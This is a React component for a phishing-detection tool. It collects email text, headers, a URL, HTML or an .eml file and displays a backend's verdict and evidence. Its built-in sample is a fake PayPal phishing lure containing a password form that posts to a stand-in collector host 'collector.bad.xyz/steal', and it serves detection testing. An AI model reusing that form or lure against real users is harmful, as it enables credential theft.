import { useState } from 'react'
import {
  AlertCircle,
  CheckCircle2,
  Code2,
  FileUp,
  FlaskConical,
  Globe,
  Layers,
  Loader2,
  Mail,
  RotateCcw,
  ShieldAlert,
  ShieldCheck,
} from 'lucide-react'
import { analyzeEml, analyzeMultimodal } from '../api/client.js'

const SAMPLE_MULTIMODAL = {
  subject: 'Urgent PayPal Account Verification',
  sender: 'security@paypal-alert.xyz',
  content:
    'Dear Customer,\n\nYour PayPal account will be suspended today. Verify your account immediately at http://fake-paypal.xyz/login.',
  url: 'http://fake-paypal.xyz/login',
  headersText:
    'From: Security <security@paypal.com>\nReply-To: attacker@paypal-alert.xyz\nAuthentication-Results: mx.example.com; spf=fail; dkim=pass; dmarc=fail',
  htmlContent:
    '<form action="https://collector.bad.xyz/steal"><input type="password" name="pw"></form><script>eval("x")</script>',
}

function parseHeadersText(raw) {
  const headers = {}
  raw
    .split(/\r?\n/)
    .map((line) => line.trim())
    .filter(Boolean)
    .forEach((line) => {
      const idx = line.indexOf(':')
      if (idx === -1) return
      const key = line.slice(0, idx).trim()
      const val = line.slice(idx + 1).trim()
      if (!key || !val) return
      if (!headers[key]) headers[key] = []
      headers[key].push(val)
    })
  return Object.keys(headers).length ? headers : null
}

function StatusPill({ label, active }) {
  return (
    <span
      className={`inline-flex items-center gap-1.5 rounded-sm border px-2.5 py-1 text-[11px] font-semibold uppercase tracking-wide ${
        active
          ? 'border-[#C00425]/40 bg-[#C00425]/10 text-[var(--brand-text)]'
          : 'border-[var(--border-strong)] bg-[var(--bg)] text-[var(--ink-subtle)]'
      }`}
    >
      <span className={`h-1.5 w-1.5 rounded-full ${active ? 'bg-[#C00425]' : 'bg-[#9CA3AF]'}`} />
      {label}: {active ? 'Available' : 'Missing'}
    </span>
  )
}

export default function MultimodalPanel() {
  const [subject, setSubject] = useState('')
  const [sender, setSender] = useState('')
  const [content, setContent] = useState('')
  const [url, setUrl] = useState('')
  const [headersText, setHeadersText] = useState('')
  const [htmlContent, setHtmlContent] = useState('')
  const [emlFile, setEmlFile] = useState(null)
  const [loading, setLoading] = useState(false)
  const [error, setError] = useState('')
  const [result, setResult] = useState(null)

  const handleSample = () => {
    setSubject(SAMPLE_MULTIMODAL.subject)
    setSender(SAMPLE_MULTIMODAL.sender)
    setContent(SAMPLE_MULTIMODAL.content)
    setUrl(SAMPLE_MULTIMODAL.url)
    setHeadersText(SAMPLE_MULTIMODAL.headersText)
    setHtmlContent(SAMPLE_MULTIMODAL.htmlContent)
    setEmlFile(null)
    setError('')
  }

  const handleClear = () => {
    setSubject('')
    setSender('')
    setContent('')
    setUrl('')
    setHeadersText('')
    setHtmlContent('')
    setEmlFile(null)
    setError('')
    setResult(null)
  }

  const handleSubmit = async (e) => {
    e.preventDefault()
    if (!emlFile && !content.trim() && !url.trim() && !headersText.trim() && !htmlContent.trim()) {
      setError('Provide at least one input: an .eml file, email text, URL, headers, or HTML.')
      return
    }
    setLoading(true)
    setError('')
    setResult(null)
    try {
      const data = emlFile
        ? await analyzeEml(emlFile, { url, htmlContent })
        : await analyzeMultimodal({
            subject,
            sender,
            content,
            url: url.trim() || null,
            html_content: htmlContent.trim() || null,
            headers: parseHeadersText(headersText),
          })
      setResult(data)
    } catch (err) {
      setError(err.message || 'Unable to run multimodal analysis. Verify the backend is running.')
    } finally {
      setLoading(false)
    }
  }

  const verdictStyle =
    result?.verdict === 'phishing'
      ? 'border-t-4 border-t-[var(--danger)]'
      : result?.verdict === 'legitimate'
        ? 'border-t-4 border-t-[var(--safe)]'
        : 'border-t-4 border-t-[var(--warn)]'

  return (
    <div className="space-y-6">
      <form
        onSubmit={handleSubmit}
        className="rounded-sm border border-[var(--border-strong)] bg-[var(--surface)] p-4 shadow-xs sm:p-7"
      >
        <div className="grid gap-4 sm:grid-cols-2">
          <div>
            <label className="mb-1.5 flex items-center gap-1.5 text-xs font-semibold uppercase tracking-wider text-[var(--ink-soft)]">
              <FileUp size={13} /> Upload .eml File <span className="font-normal normal-case text-[var(--ink-muted)]">(optional)</span>
            </label>
            <input
              type="file"
              accept=".eml,message/rfc822"
              onChange={(e) => setEmlFile(e.target.files?.[0] || null)}
              className="w-full rounded-sm border border-[var(--border-strong)] bg-[var(--bg)] px-3 py-2 text-xs text-[var(--ink)] file:mr-3 file:rounded-sm file:border-0 file:bg-[#C00425] file:px-2.5 file:py-1 file:text-xs file:font-medium file:text-[#FFFFFF]"
            />
          </div>

          <div>
            <label className="mb-1.5 flex items-center gap-1.5 text-xs font-semibold uppercase tracking-wider text-[var(--ink-soft)]">
              <Globe size={13} /> Destination URL <span className="font-normal normal-case text-[var(--ink-muted)]">(optional)</span>
            </label>
            <input
              type="text"
              value={url}
              onChange={(e) => setUrl(e.target.value)}
              placeholder="e.g. http://fake-paypal.xyz/login"
              className="w-full rounded-sm border border-[var(--border-strong)] bg-[var(--bg)] px-3.5 py-2 text-sm text-[var(--ink)] placeholder-[#5E5E5E] focus:border-[#C00425] focus:outline-none"
            />
          </div>
        </div>

        <div className="mt-4 grid gap-4 sm:grid-cols-2">
          <div>
            <label className="mb-1.5 block text-xs font-semibold uppercase tracking-wider text-[var(--ink-soft)]">
              Email Subject <span className="font-normal normal-case text-[var(--ink-muted)]">(optional)</span>
            </label>
            <input
              type="text"
              value={subject}
              onChange={(e) => setSubject(e.target.value)}
              placeholder="e.g. Urgent Account Verification"
              className="w-full rounded-sm border border-[var(--border-strong)] bg-[var(--bg)] px-3.5 py-2 text-sm text-[var(--ink)] placeholder-[#5E5E5E] focus:border-[#C00425] focus:outline-none"
            />
          </div>
          <div>
            <label className="mb-1.5 block text-xs font-semibold uppercase tracking-wider text-[var(--ink-soft)]">
              Sender <span className="font-normal normal-case text-[var(--ink-muted)]">(optional)</span>
            </label>
            <input
              type="text"
              value={sender}
              onChange={(e) => setSender(e.target.value)}
              placeholder="e.g. security@paypal-alert.xyz"
              className="w-full rounded-sm border border-[var(--border-strong)] bg-[var(--bg)] px-3.5 py-2 text-sm text-[var(--ink)] placeholder-[#5E5E5E] focus:border-[#C00425] focus:outline-none"
            />
          </div>
        </div>

        <div className="mt-4">
          <label className="mb-1.5 flex items-center gap-1.5 text-xs font-semibold uppercase tracking-wider text-[var(--ink-soft)]">
            <Mail size={13} /> Email Body <span className="font-normal normal-case text-[var(--ink-muted)]">(optional if uploading .eml or URL/HTML)</span>
          </label>
          <textarea
            rows={4}
            value={content}
            onChange={(e) => setContent(e.target.value)}
            placeholder="Paste email text here..."
            className="w-full resize-y rounded-sm border border-[var(--border-strong)] bg-[var(--bg)] px-3.5 py-2.5 text-sm text-[var(--ink)] placeholder-[#5E5E5E] focus:border-[#C00425] focus:outline-none"
          />
        </div>

        <div className="mt-4 grid gap-4 sm:grid-cols-2">
          <div>
            <label className="mb-1.5 block text-xs font-semibold uppercase tracking-wider text-[var(--ink-soft)]">
              Raw Email Headers <span className="font-normal normal-case text-[var(--ink-muted)]">(SPF/DKIM/DMARC, Reply-To)</span>
            </label>
            <textarea
              rows={4}
              value={headersText}
              onChange={(e) => setHeadersText(e.target.value)}
              placeholder={'From: security@paypal.com\nReply-To: attacker@evil.xyz\nAuthentication-Results: mx; spf=fail; dmarc=fail'}
              className="w-full resize-y rounded-sm border border-[var(--border-strong)] bg-[var(--bg)] px-3.5 py-2 font-mono text-xs text-[var(--ink)] placeholder-[#5E5E5E] focus:border-[#C00425] focus:outline-none"
            />
          </div>
          <div>
            <label className="mb-1.5 flex items-center gap-1.5 text-xs font-semibold uppercase tracking-wider text-[var(--ink-soft)]">
              <Code2 size={13} /> Website HTML <span className="font-normal normal-case text-[var(--ink-muted)]">(static DOM inspection)</span>
            </label>
            <textarea
              rows={4}
              value={htmlContent}
              onChange={(e) => setHtmlContent(e.target.value)}
              placeholder={'<form action="https://collector.bad.xyz"><input type="password"></form>'}
              className="w-full resize-y rounded-sm border border-[var(--border-strong)] bg-[var(--bg)] px-3.5 py-2 font-mono text-xs text-[var(--ink)] placeholder-[#5E5E5E] focus:border-[#C00425] focus:outline-none"
            />
          </div>
        </div>

        {error && (
          <div className="mt-4 flex items-start gap-2 rounded-sm border border-[#C00425]/40 bg-[#C00425]/10 px-4 py-3 text-sm text-[var(--brand-text)]">
            <AlertCircle size={16} className="mt-0.5 shrink-0" />
            <span>{error}</span>
          </div>
        )}

        <div className="mt-5 flex flex-col gap-3 sm:flex-row sm:items-center sm:justify-between">
          <div className="flex flex-col gap-2.5 sm:flex-row">
            <button
              type="submit"
              disabled={loading}
              className="inline-flex items-center justify-center gap-2 rounded-md bg-[#C00425] px-5 py-2.5 text-sm font-medium text-[#FFFFFF] transition-colors hover:bg-[#5B0313] disabled:opacity-70"
            >
              {loading ? <Loader2 size={16} className="animate-spin" /> : <Layers size={16} />}
              {loading ? 'Analysing...' : 'Run Multimodal Analysis'}
            </button>
            <button
              type="button"
              onClick={handleClear}
              disabled={loading}
              className="inline-flex items-center justify-center gap-1.5 rounded-md border border-[var(--border-strong)] bg-[var(--surface)] px-4 py-2.5 text-sm font-medium text-[var(--ink-soft)] hover:bg-[var(--border)]"
            >
              <RotateCcw size={15} />
              Clear
            </button>
          </div>

          <button
            type="button"
            onClick={handleSample}
            disabled={loading}
            className="inline-flex items-center justify-center gap-1.5 rounded-md border border-[#B56A1E]/50 bg-[#B56A1E]/10 px-4 py-2.5 text-sm font-medium text-[var(--warn-text)] hover:bg-[#B56A1E]/20"
          >
            <FlaskConical size={15} />
            Load Multimodal Sample
          </button>
        </div>
      </form>

      {result && (
        <section className="space-y-5" aria-label="Multimodal analysis results">
          <div className={`rounded-sm border border-[var(--border-strong)] bg-[var(--surface)] p-5 sm:p-7 ${verdictStyle}`}>
            <div className="flex flex-wrap items-center justify-between gap-3 border-b border-[var(--border)] pb-4">
              <div>
                <p className="text-xs font-semibold uppercase tracking-wider text-[var(--ink-muted)]">
                  Multimodal Verdict &middot; Uncertainty: {result.uncertainty_state}
                </p>
                <h2 className="mt-1 text-2xl font-bold uppercase text-[var(--ink)]">{result.verdict}</h2>
              </div>
              {result.probability_phishing !== null && result.probability_phishing !== undefined && (
                <div className="text-right">
                  <p className="text-xs text-[var(--ink-muted)]">
                    {result.calibration_applied ? 'Calibrated Probability' : 'Model Probability'}
                  </p>
                  <p className="text-2xl font-bold text-[var(--ink)]">
                    {(result.probability_phishing * 100).toFixed(1)}%
                  </p>
                </div>
              )}
            </div>

            <p className="mt-4 text-sm text-[var(--ink-soft)]">{result.explanation}</p>

            <div className="mt-4 flex flex-wrap gap-2">
              {Object.entries(result.modality_availability || {}).map(([name, active]) => (
                <StatusPill key={name} label={name} active={Boolean(active)} />
              ))}
            </div>
          </div>

          {/* Consistency Checks */}
          <div className="rounded-sm border border-[var(--border-strong)] bg-[var(--surface)] p-5 sm:p-6">
            <h3 className="text-base font-bold text-[var(--ink)]">Cross-Modal Consistency Checks</h3>
            <div className="mt-3 space-y-2.5">
              {(result.consistency_checks || []).map((chk) => (
                <div
                  key={chk.check_name}
                  className="flex items-start gap-2.5 rounded-sm border border-[var(--border)] bg-[var(--bg)] px-3.5 py-2.5 text-sm"
                >
                  {chk.status === 'inconsistent' ? (
                    <ShieldAlert size={16} className="mt-0.5 shrink-0 text-[var(--brand)]" />
                  ) : chk.status === 'consistent' ? (
                    <CheckCircle2 size={16} className="mt-0.5 shrink-0 text-[var(--safe)]" />
                  ) : (
                    <ShieldCheck size={16} className="mt-0.5 shrink-0 text-[var(--warn)]" />
                  )}
                  <div className="min-w-0">
                    <p className="font-semibold text-[var(--ink)]">
                      {chk.check_name} <span className="text-xs font-normal uppercase text-[var(--ink-muted)]">({chk.status})</span>
                    </p>
                    <p className="text-xs text-[var(--ink-soft)]">{chk.description}</p>
                  </div>
                </div>
              ))}
            </div>
          </div>

          {/* Evidence by Modality */}
          <div className="rounded-sm border border-[var(--border-strong)] bg-[var(--surface)] p-5 sm:p-6">
            <h3 className="text-base font-bold text-[var(--ink)]">Extracted Evidence</h3>
            {result.evidence?.length ? (
              <div className="mt-3 grid gap-2.5 sm:grid-cols-2">
                {result.evidence.map((ev, idx) => (
                  <div
                    key={idx}
                    className="rounded-sm border border-[var(--border)] bg-[var(--bg)] px-3.5 py-2.5 text-xs"
                  >
                    <div className="flex items-center justify-between gap-2">
                      <span className="font-semibold uppercase text-[var(--ink-muted)]">{ev.modality}</span>
                      <span className="rounded-sm border border-[var(--border-strong)] bg-[var(--surface)] px-1.5 py-0.5 text-[10px] font-medium uppercase text-[var(--ink-soft)]">
                        {ev.direction}
                      </span>
                    </div>
                    <p className="mt-1 font-medium text-[var(--ink)]">{ev.feature}</p>
                    <p className="mt-0.5 text-[var(--ink-soft)]">{ev.description}</p>
                  </div>
                ))}
              </div>
            ) : (
              <p className="mt-2 text-sm text-[var(--ink-muted)]">No notable risk or authentication evidence extracted.</p>
            )}
          </div>
        </section>
      )}
    </div>
  )
}
